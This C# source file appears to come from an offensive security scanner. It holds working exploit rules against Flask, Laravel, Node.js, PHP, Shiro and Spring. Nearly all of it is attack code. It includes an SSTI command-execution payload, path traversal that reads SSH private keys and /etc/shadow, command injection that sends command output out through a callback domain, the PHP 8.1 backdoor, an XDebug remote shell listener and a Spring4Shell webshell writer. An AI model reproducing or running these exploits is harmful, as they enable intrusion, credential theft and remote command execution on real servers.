using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Text.Json;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class FrameworkCatalog
{
    private const string Form = "application/x-www-form-urlencoded";
    private static readonly IReadOnlyDictionary<string, string> FormHeaders = PocRules.Headers("Content-Type", Form);

    public static readonly IReadOnlyList<PocRule> Rules = CoreRules()
        .Concat(Struct2Rules()).Concat(ThinkPhpRules()).ToArray();

    private static IEnumerable<PocRule> CoreRules()
    {
        yield return PocRules.Rule("framework/flask/flask_ssti.py", "framework", "Flask-ssti 代码执行漏洞",
            "https://blog.csdn.net/yukinorong/article/details/106938717", async execution =>
            {
                var first = Random.Shared.Next(1000, 10000);
                var second = Random.Shared.Next(1000, 10000);
                var path = $"/?name={{{{ {first}*{second} }}}}";
                var response = await execution.GetAsync(path).ConfigureAwait(false);
                var matched = response.Text.Contains((first * second).ToString(), StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "模板表达式被求值" : "响应中未出现随机乘积", response);
                outcome.Data["payload"] = response.Uri.ToString();
                return outcome;
            }, async execution =>
            {
                var baseline = await execution.GetAsync("/?name=").ConfigureAwait(false);
                const string prefix = "?name=%7b%25%20%66%6f%72%20%63%20%69%6e%20%5b%5d%2e%5f%5f%63%6c%61%73%73%5f%5f%2e%5f%5f%62%61%73%65%5f%5f%2e%5f%5f%73%75%62%63%6c%61%73%73%65%73%5f%5f%28%29%20%25%7d%0d%0a%7b%25%20%69%66%20%63%2e%5f%5f%6e%61%6d%65%5f%5f%20%3d%3d%20%27%63%61%74%63%68%5f%77%61%72%6e%69%6e%67%73%27%20%25%7d%0d%0a%20%20%7b%25%20%66%6f%72%20%62%20%69%6e%20%63%2e%5f%5f%69%6e%69%74%5f%5f%2e%5f%5f%67%6c%6f%62%61%6c%73%5f%5f%2e%76%61%6c%75%65%73%28%29%20%25%7d%0d%0a%20%20%7b%25%20%69%66%20%62%2e%5f%5f%63%6c%61%73%73%5f%5f%20%3d%3d%20%7b%7d%2e%5f%5f%63%6c%61%73%73%5f%5f%20%25%7d%0d%0a%20%20%20%20%7b%25%20%69%66%20%27%65%76%61%6c%27%20%69%6e%20%62%2e%6b%65%79%73%28%29%20%25%7d%0d%0a%20%20%20%20%20%20%7b%7b%20%62%5b%27%65%76%61%6c%27%5d%28%27%5f%5f%69%6d%70%6f%72%74%5f%5f%28%22%6f%73%22%29%2e%70%6f%70%65%6e%28%22";
                const string suffix = "%22%29%2e%72%65%61%64%28%29%27%29%20%7d%7d%0d%0a%20%20%20%20%7b%25%20%65%6e%64%69%66%20%25%7d%0d%0a%20%20%7b%25%20%65%6e%64%69%66%20%25%7d%0d%0a%20%20%7b%25%20%65%6e%64%66%6f%72%20%25%7d%0d%0a%7b%25%20%65%6e%64%69%66%20%25%7d%0d%0a%7b%25%20%65%6e%64%66%6f%72%20%25%7d";
                var command = execution.Command();
                var response = await execution.GetAsync(prefix + PocText.UrlEncode(command) + suffix).ConfigureAwait(false);
                var before = baseline.Text.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries).ToHashSet(StringComparer.Ordinal);
                var difference = string.Join(Environment.NewLine, response.Text.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries).Where(x => !before.Contains(x)));
                var outcome = PocOutcome.From(response.IsSuccess, response.IsSuccess
                    ? "已执行命令并按基线响应提取差异" : "SSTI 命令请求未获得成功 HTTP 响应", response);
                outcome.Data["command"] = command;
                outcome.Data["command_output"] = PocText.Excerpt(difference);
                return outcome;
            }).Document("verify", "GET", "/?name={{随机数*随机数}}", "响应包含对应乘积")
            .Document("attack", "GET", "Flask SSTI popen payload", "返回相对空模板的响应差异");

        yield return PocRules.Rule("framework/laravel/CVE_2017_16894.py", "framework", "Laravel DEBUG 敏感数据泄露(CVE-2017-16894)", "", async execution =>
        {
            var env = await execution.GetAsync("/.env").ConfigureAwait(false);
            if (!env.Text.Contains("APP_NAME=Laravel", StringComparison.Ordinal)) return PocOutcome.No(".env 未泄露 APP_NAME=Laravel", env);
            var home = await execution.GetAsync().ConfigureAwait(false);
            var matched = !home.Text.Contains("APP_NAME=Laravel", StringComparison.Ordinal);
            var outcome = PocOutcome.From(matched, matched ? ".env 可独立读取且首页不包含相同内容" : "首页也包含标记，排除误报", env);
            outcome.Data["verify"] = env.Uri.ToString();
            return outcome;
        }).Document("verify", "GET", "/.env", "包含 APP_NAME=Laravel，且首页不包含该标记");

        yield return PocRules.Rule("framework/laravel/CVE_2021_3129.py", "framework", "CVE-2021-3129-Laravel Debug mode 远程代码执行漏洞",
            "https://github.com/vulhub/vulhub/tree/master/laravel/CVE-2021-3129", Laravel3129VerifyAsync)
            .Document("verify", "POST", "/_ignition/execute-solution", "清理日志、写入对应平台 PHAR、反序列化后 /fuckyou.php 返回 200", FormHeaders);

        yield return PocRules.Rule("framework/nodejs/CVE_2017_14849.py", "framework", "Node.js 目录穿越漏洞(CVE-2017-14849)",
            "https://www.cnblogs.com/r00tuser/p/7805005.html", async execution =>
            {
                const string prefix = "/data/../../../a/../../../../";
                var passwd = await execution.GetAsync(prefix + "etc/passwd").ConfigureAwait(false);
                var hosts = await execution.GetAsync(prefix + "etc/hosts").ConfigureAwait(false);
                var matched = passwd.Text.Contains("root:x:", StringComparison.Ordinal) && hosts.Text.Contains("localhost", StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "同时读取到 /etc/passwd 与 /etc/hosts" : "两个系统文件的特征未同时出现", passwd);
                outcome.Data["payload"] = passwd.Uri.ToString();
                outcome.Data["hosts_response"] = PocText.Excerpt(hosts.Text);
                return outcome;
            }, execution => PocRules.ReadFilesAsync(execution, NodeReadFiles, file => "/data/../../../a/../../../.." + file))
            .Document("verify", "GET", "/data/../../../a/../../../../etc/passwd", "passwd 包含 root:x: 且 hosts 包含 localhost")
            .Document("attack", "GET", "Node 路径穿越文件清单", "逐项返回读取内容");

        yield return PocRules.Rule("framework/nodejs/CVE_2021_21315.py", "framework", "Node.js命令注入漏洞(CVE-2021-21315)",
            "https://blog.csdn.net/xuandao_ahfengren/article/details/115549714", async execution =>
            {
                var response = await execution.GetAsync("/api/getServices?name[]=%24(whoami)").ConfigureAwait(false);
                var matched = response.StatusCode == 200 && response.Text.Contains("whoami", StringComparison.Ordinal)
                    && response.Text.Contains("pcpu", StringComparison.Ordinal) && response.Text.Contains("pmem", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "服务接口返回 whoami、pcpu、pmem 特征" : "状态或响应特征不完整", response);
            }, execution => PocRules.OobAsync(execution, async domain =>
            {
                var command = execution.Command();
                var path = "/api/getServices?name[]=%24(ping%20`" + PocText.UrlEncode(command) + "`." + domain + ")";
                try { await execution.GetAsync(path).ConfigureAwait(false); }
                catch (HttpRequestException) { }
            })).Document("verify", "GET", "/api/getServices?name[]=$(whoami)", "HTTP 200 且包含 whoami、pcpu、pmem")
            .Document("attack", "GET", "/api/getServices?name[]=$(ping `{command}`.dnslog)", "带外平台观察到令牌");

        var phpHeaders = PocRules.Headers("Accept", "*/*", "Accept-Language", "en", "User-Agentt", "zerodiumvar_dump(233*233);", "Connection", "close");
        yield return PocRules.Get("framework/php/php_81_backdoor.py", "framework", "PHP 8.1.0-dev 开发版本后门",
            "https://github.com/vulhub/vulhub/blob/master/php/8.1-backdoor/README.zh-cn.md", "", @"int\(54289\)", true, headers: phpHeaders,
            attack: async execution =>
            {
                var command = execution.Command();
                var headers = PocRules.Headers("Accept", "*/*", "Accept-Language", "en", "Connection", "close",
                    "User-Agentt", "zerodiumsystem(\"" + command.Replace("\\", "\\\\").Replace("\"", "\\\"") + "\");");
                var response = await execution.GetAsync("", headers).ConfigureAwait(false);
                var outcome = PocOutcome.From(response.IsSuccess, response.IsSuccess
                    ? "已通过 User-Agentt 执行一次 zerodiumsystem 命令" : "PHP 后门命令请求未获得成功 HTTP 响应", response);
                outcome.Data["command"] = command;
                return outcome;
            }).Document("attack", "GET", "/", "User-Agentt 中 zerodiumsystem 命令响应", phpHeaders);

        yield return PocRules.Rule("framework/php/php_xdebug_rce.py", "framework", "PHP XDebug 远程调试代码执行漏洞(无回显)",
            "https://github.com/vulhub/vulhub/blob/master/php/xdebug-rce/exp.py", execution => PocRules.OobAsync(execution, async domain =>
            {
                try { await execution.GetAsync("?XDEBUG_SESSION_START=phpstorm", PocRules.Headers("X-Forwarded-For", domain)).ConfigureAwait(false); }
                catch (HttpRequestException) { }
            }), XdebugAttackAsync).Document("verify", "GET", "/?XDEBUG_SESSION_START=phpstorm", "X-Forwarded-For 带外域名被解析", PocRules.Headers("X-Forwarded-For", "{dnslog-domain}"))
            .Document("attack", "TCP+GET", "options.listen-port DBGp listener + XDEBUG_SESSION_START", "接收 DBGp XML 并解码 CDATA 命令输出");

        const string shiroPayload = "3vakOJDcITulYawMdd4UijbPyPpv8wZkOZ7Yt0wBjT4GCmUbx1yXymqb1BLnkvBmJlQ/AWSKtysv9yV4IwHA2sr41OgrkhFABXpf3OJd8xei5RUuTMJVEVklCQuZD/diciR0hSKqwlw0vJ40XU41Osv2wsVVIurD7FoGziYufa74Jbo1VW7oWtWVNyaRLVyA";
        yield return PocRules.Rule("framework/shiro/shiro_defaultkey.py", "framework", "Shiro 默认密钥", "https://github.com/feihong-cs/ShiroExploit", async execution =>
        {
            var probe = await execution.GetAsync("", PocRules.Headers("Cookie", "rememberMe=123")).ConfigureAwait(false);
            if (!probe.Header("Set-Cookie").Contains("rememberMe=deleteMe", StringComparison.OrdinalIgnoreCase))
                return PocOutcome.No("未识别到 Shiro rememberMe=deleteMe 指纹", probe);
            var response = await execution.GetAsync("", PocRules.Headers("Cookie", "rememberMe=" + shiroPayload)).ConfigureAwait(false);
            var matched = !response.Header("Set-Cookie").Contains("rememberMe=deleteMe", StringComparison.OrdinalIgnoreCase);
            var outcome = PocOutcome.From(matched, matched ? "固定默认密钥构造的 rememberMe 未被淘汰" : "服务端拒绝了默认密钥 Cookie", response);
            outcome.Data["key"] = "kPH+bIxk5D2deZiIxcaaaA==";
            return outcome;
        }).Document("verify", "GET", "/", "先用 rememberMe=123 获得 deleteMe，再用默认密钥 payload 后响应不含 deleteMe");

        yield return PocRules.Rule("framework/spring/CVE_2018_1273.py", "framework", "spring 代码执行(CVE-2018-1273)",
            "https://www.cnblogs.com/cute-puli/p/15338017.html", async execution =>
            {
                var home = await execution.GetAsync().ConfigureAwait(false);
                if (home.StatusCode != 404 || !home.Text.Contains("timestamp", StringComparison.Ordinal) || !home.Text.Contains("status", StringComparison.Ordinal))
                    return PocOutcome.No("首页不符合 Spring 错误页指纹", home);
                var one = await execution.SendAsync("POST", "/users", "username[#this.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"whoami\")]", FormHeaders).ConfigureAwait(false);
                var two = await execution.SendAsync("POST", "/users", "username[#this.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"aaaaaa\")]", FormHeaders).ConfigureAwait(false);
                var matched = one.StatusCode == 500 && two.StatusCode == 500 && one.Text.Contains("Invalid property", StringComparison.Ordinal) && two.Text.Contains("A problem occurred", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "两个 SpEL 请求均产生预期 500 错误特征" : "SpEL 错误特征不完整", one);
            }, execution => PocRules.OobAsync(execution, async domain =>
            {
                var command = execution.Command("ping " + domain);
                var body = "username[#this.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"" + command.Replace("\"", "\\\"") + "\")]";
                try { await execution.SendAsync("POST", "/users", body, FormHeaders).ConfigureAwait(false); } catch (HttpRequestException) { }
            })).Document("verify", "POST", "/users", "首页为 Spring 404，两个 SpEL 请求均 500 且分别含 Invalid property/A problem occurred", FormHeaders)
            .Document("attack", "POST", "/users", "options.command 执行后检查带外回连", FormHeaders);

        yield return PocRules.Rule("framework/spring/CVE_2021_21234.py", "framework", "Spring Boot 目录遍历 （CVE-2021-21234）",
            "https://blog.csdn.net/ML_Team/article/details/121032049", async execution =>
            {
                const string suffix = "&base=../../../../../../../../../../../../";
                var passwd = await execution.GetAsync("/manage/log/view?filename=/etc/passwd" + suffix).ConfigureAwait(false);
                var hosts = await execution.GetAsync("/manage/log/view?filename=/etc/hosts" + suffix).ConfigureAwait(false);
                var matched = passwd.Text.Contains("root:x:", StringComparison.Ordinal) && hosts.Text.Contains("localhost", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "两个日志穿越读取均成功" : "passwd/hosts 特征不完整", passwd);
            }, execution => PocRules.ReadFilesAsync(execution, new[] { "/etc/passwd", "/etc/hosts", "/etc/shadow" },
                file => "/manage/log/view?filename=" + file + "&base=../../../../../../../../../../../../"))
            .Document("verify", "GET", "/manage/log/view?filename=/etc/passwd&base=../../../../../../../../../../../../", "passwd 含 root:x: 且 hosts 含 localhost")
            .Document("attack", "GET", "passwd/hosts/shadow", "返回三个文件的读取结果");

        yield return PocRules.Rule("framework/spring/CVE_2022_22947.py", "framework", "Spring Cloud Gateway Actuator API SpEL 代码注入 (CVE-2022-22947)",
            "https://mp.weixin.qq.com/s/kCbcKuPqy9Ar-arjMYgUmw", Spring22947VerifyAsync)
            .Document("verify", "POST", "/actuator/gateway/routes/{random} + /refresh", "创建返回 201，refresh 返回 200，路由内容含 uid/gid/groups", PocRules.Headers("Content-Type", "application/json"));

        yield return PocRules.Rule("framework/spring/CVE_2022_22965.py", "framework", "Spring Framework 远程命令执行漏洞(CVE-2022-22965)",
            "https://github.com/reznok/Spring4Shell-POC/blob/master/exploit.py, https://github.com/liudonghua123/spring-core-rce/blob/main/spring-core-rce-exp.py", Spring22965VerifyAsync)
            .Document("verify", "POST", "Spring4Shell AccessLogValve 多阶段 payload", "JSP 探测、写入、清理 pattern 后，webshell 与随机 404 页面状态不同或 webshell 返回 500", FormHeaders);

        yield return PocRules.Rule("framework/spring/jolokia_logback_jndi_rce.py", "framework", "jolokia logback JNDI RCE",
            "https://github.com/LandGrey/SpringBootVulExploit#0x04jolokia-logback-jndi-rce", async execution =>
            {
                var response = await execution.GetAsync("/jolokia/list").ConfigureAwait(false);
                var matched = response.StatusCode == 200 && execution.Match(@"ch\.qos\.logback\.classic\.jmx\.JMXConfigurator", response.Text)
                    && response.Text.Contains("reloadByURL", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "Jolokia 暴露 JMXConfigurator/reloadByURL" : "Logback JMXConfigurator 特征不完整", response);
            }).Document("verify", "GET", "/jolokia/list", "HTTP 200 且包含 JMXConfigurator、reloadByURL");
        yield return PocRules.Rule("framework/spring/jolokia_realm_jndi_rce.py", "framework", "jolokia Realm JNDI RCE",
            "https://github.com/LandGrey/SpringBootVulExploit#0x05jolokia-realm-jndi-rce", async execution =>
            {
                var response = await execution.GetAsync("/jolokia/list").ConfigureAwait(false);
                var matched = response.StatusCode == 200 && response.Text.Contains("type=MBeanFactory", StringComparison.Ordinal) && response.Text.Contains("createJNDIRealm", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "Jolokia 暴露 MBeanFactory/createJNDIRealm" : "JNDI Realm MBean 特征不完整", response);
            }).Document("verify", "GET", "/jolokia/list", "HTTP 200 且同时包含 type=MBeanFactory、createJNDIRealm");
    }

    private static readonly string[] NodeReadFiles =
    [
        "/etc/passwd", "/etc/group", "/etc/hosts", "/etc/motd", "/etc/issue", "/etc/bashrc",
        "/etc/apache2/apache2.conf", "/etc/apache2/ports.conf", "/etc/apache2/sites-available/default",
        "/etc/httpd/conf/httpd.conf", "/etc/httpd/conf.d", "/etc/httpd/logs/access.log", "/etc/httpd/logs/access_log",
        "/etc/httpd/logs/error.log", "/etc/httpd/logs/error_log", "/etc/init.d/apache2", "/etc/mysql/my.cnf", "/etc/nginx.conf",
        "/opt/lampp/logs/access_log", "/opt/lampp/logs/error_log", "/opt/lamp/log/access_log", "/opt/lamp/logs/error_log",
        "/proc/self/environ", "/proc/version", "/proc/cmdline", "/proc/mounts", "/proc/config.gz", "/root/.bashrc",
        "/root/.bash_history", "/root/.ssh/authorized_keys", "/root/.ssh/id_rsa", "/root/.ssh/id_rsa.keystore",
        "/root/.ssh/id_rsa.pub", "/root/.ssh/known_hosts",
    ];

    private static async Task<PocOutcome> Spring22947VerifyAsync(PocExecution execution)
    {
        var id = PocText.Token(7);
        var route = "/actuator/gateway/routes/" + id;
        var payload = JsonSerializer.Serialize(new
        {
            id,
            filters = new[] { new { name = "AddResponseHeader", args = new { name = "Result", value = "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}" } } },
            uri = "http://example.com",
        });
        var headers = PocRules.Headers("Content-Type", "application/json", "Accept", "*/*", "Accept-Language", "en", "Connection", "close");
        var created = await execution.SendAsync("POST", route, payload, headers, "application/json").ConfigureAwait(false);
        if (created.StatusCode != 201) return PocOutcome.No("路由创建未返回 201", created);
        var refreshed = await execution.SendAsync("POST", "/actuator/gateway/refresh", "", headers, "application/json").ConfigureAwait(false);
        var check = await execution.GetAsync(route, headers).ConfigureAwait(false);
        var matched = refreshed.StatusCode == 200 && execution.Match(@"uid=.+gid=.+groups=.+", check.Text);
        var outcome = PocOutcome.From(matched, matched ? "Actuator 路由执行 id 并泄露用户组信息" : "refresh 或路由结果不符合成功条件", check);
        outcome.Data["payload"] = check.Uri.ToString();
        outcome.Data["route_id"] = id;
        return outcome;
    }

    private static async Task<PocOutcome> Spring22965VerifyAsync(PocExecution execution)
    {
        var filename = PocText.Token(7);
        var shell = "/" + filename + ".jsp?cmd=";
        var headers = PocRules.Headers("prefix", "<%", "suffix", "%>//", "c", "Runtime");
        var probe = await execution.SendAsync("POST", shell, null, headers).ConfigureAwait(false);
        var path = execution.Capture("\"path\"\\s*:\\s*\"([^\"]+)\"", probe.Text);
        if (probe.StatusCode != 404 || path != "/" + filename + ".jsp") return PocOutcome.No("目标未返回预期 JSP 404 JSON", probe);
        const string directory = "class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT";
        var fileDate = "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=_";
        var first = await execution.SendAsync("POST", "", fileDate, FormHeaders).ConfigureAwait(false);
        if (first.StatusCode != 200) return PocOutcome.No("fileDateFormat 初始化失败", first);
        var pattern = "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bprefix%7Di%20java.io.InputStream%20in%20%3D%20%25%7Bc%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%25%7Bsuffix%7Di";
        var body = string.Join("&", pattern,
            "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp", directory,
            "class.module.classLoader.resources.context.parent.pipeline.first.prefix=" + filename,
            "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=");
        var second = await execution.SendAsync("POST", "", body, FormHeaders).ConfigureAwait(false);
        if (second.StatusCode != 200) return PocOutcome.No("AccessLogValve pattern 写入失败", second);
        await Task.Delay(TimeSpan.FromSeconds(3), execution.CancellationToken).ConfigureAwait(false);
        var third = await execution.GetAsync("", headers).ConfigureAwait(false);
        await Task.Delay(TimeSpan.FromSeconds(1), execution.CancellationToken).ConfigureAwait(false);
        var cleared = await execution.SendAsync("POST", "", "class.module.classLoader.resources.context.parent.pipeline.first.pattern=", FormHeaders).ConfigureAwait(false);
        await Task.Delay(TimeSpan.FromSeconds(5), execution.CancellationToken).ConfigureAwait(false);
        var check = await execution.GetAsync(shell).ConfigureAwait(false);
        var random = await execution.GetAsync("/" + PocText.Token(5)).ConfigureAwait(false);
        var matched = cleared.StatusCode == 200 && random.StatusCode != check.StatusCode || check.StatusCode == 500;
        var outcome = PocOutcome.From(matched, matched ? "Spring4Shell 多阶段写入及 webshell 差异检查成功" : "最终 webshell 状态未满足原始判定", check);
        outcome.Data["webshell"] = execution.Url(shell);
        outcome.Data["intermediate_status"] = third.StatusCode.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> XdebugAttackAsync(PocExecution execution)
    {
        var listenPort = execution.OptionInt("listen-port", 9000, 1, 65535);
        var callbackHost = execution.Option("callback-host", execution.Request.Option("listen-host", "127.0.0.1"));
        var listener = new TcpListener(IPAddress.Any, listenPort);
        listener.Start();
        try
        {
            using var timeout = CancellationTokenSource.CreateLinkedTokenSource(execution.CancellationToken);
            timeout.CancelAfter(TimeSpan.FromSeconds(execution.Timeout + 5));
            var accept = listener.AcceptTcpClientAsync(timeout.Token);
            var trigger = Task.Run(async () =>
            {
                await Task.Delay(500, execution.CancellationToken).ConfigureAwait(false);
                try { await execution.GetAsync("?XDEBUG_SESSION_START=phpstorm", PocRules.Headers("X-Forwarded-For", callbackHost + ":" + listenPort)).ConfigureAwait(false); }
                catch (HttpRequestException) { }
            }, execution.CancellationToken);
            using var client = await accept.ConfigureAwait(false);
            await using var stream = client.GetStream();
            var code = execution.Option("code", "shell_exec('" + execution.Command().Replace("'", "\\'") + "');");
            var eval = Encoding.ASCII.GetBytes("eval -i 1 -- " + Convert.ToBase64String(Encoding.UTF8.GetBytes(code)) + "\0");
            await stream.WriteAsync(eval, timeout.Token).ConfigureAwait(false);
            using var received = new MemoryStream();
            var buffer = new byte[4096];
            var zeroCount = 0;
            while (zeroCount < 4 && received.Length < 1048576)
            {
                var count = await stream.ReadAsync(buffer, timeout.Token).ConfigureAwait(false);
                if (count == 0) break;
                received.Write(buffer, 0, count);
                zeroCount += buffer.Take(count).Count(value => value == 0);
            }
            await trigger.ConfigureAwait(false);
            var xml = Encoding.UTF8.GetString(received.ToArray()).Trim('\0');
            var encoded = execution.Capture(@"<!\[CDATA\[([a-z0-9=\./\+]+)\]\]>", xml);
            var output = encoded.Length == 0 ? "" : Encoding.UTF8.GetString(Convert.FromBase64String(encoded));
            var outcome = PocOutcome.From(encoded.Length > 0, encoded.Length > 0 ? "DBGp 回调收到并解码命令输出" : "已收到 DBGp 回调，但响应中没有可解码 CDATA");
            outcome.Url = execution.Target.ToString();
            outcome.Response = PocText.Excerpt(xml);
            outcome.Data["code"] = code;
            outcome.Data["command_output"] = output;
            outcome.Data["listen_port"] = listenPort.ToString();
            return outcome;
        }
        finally { listener.Stop(); }
    }
}
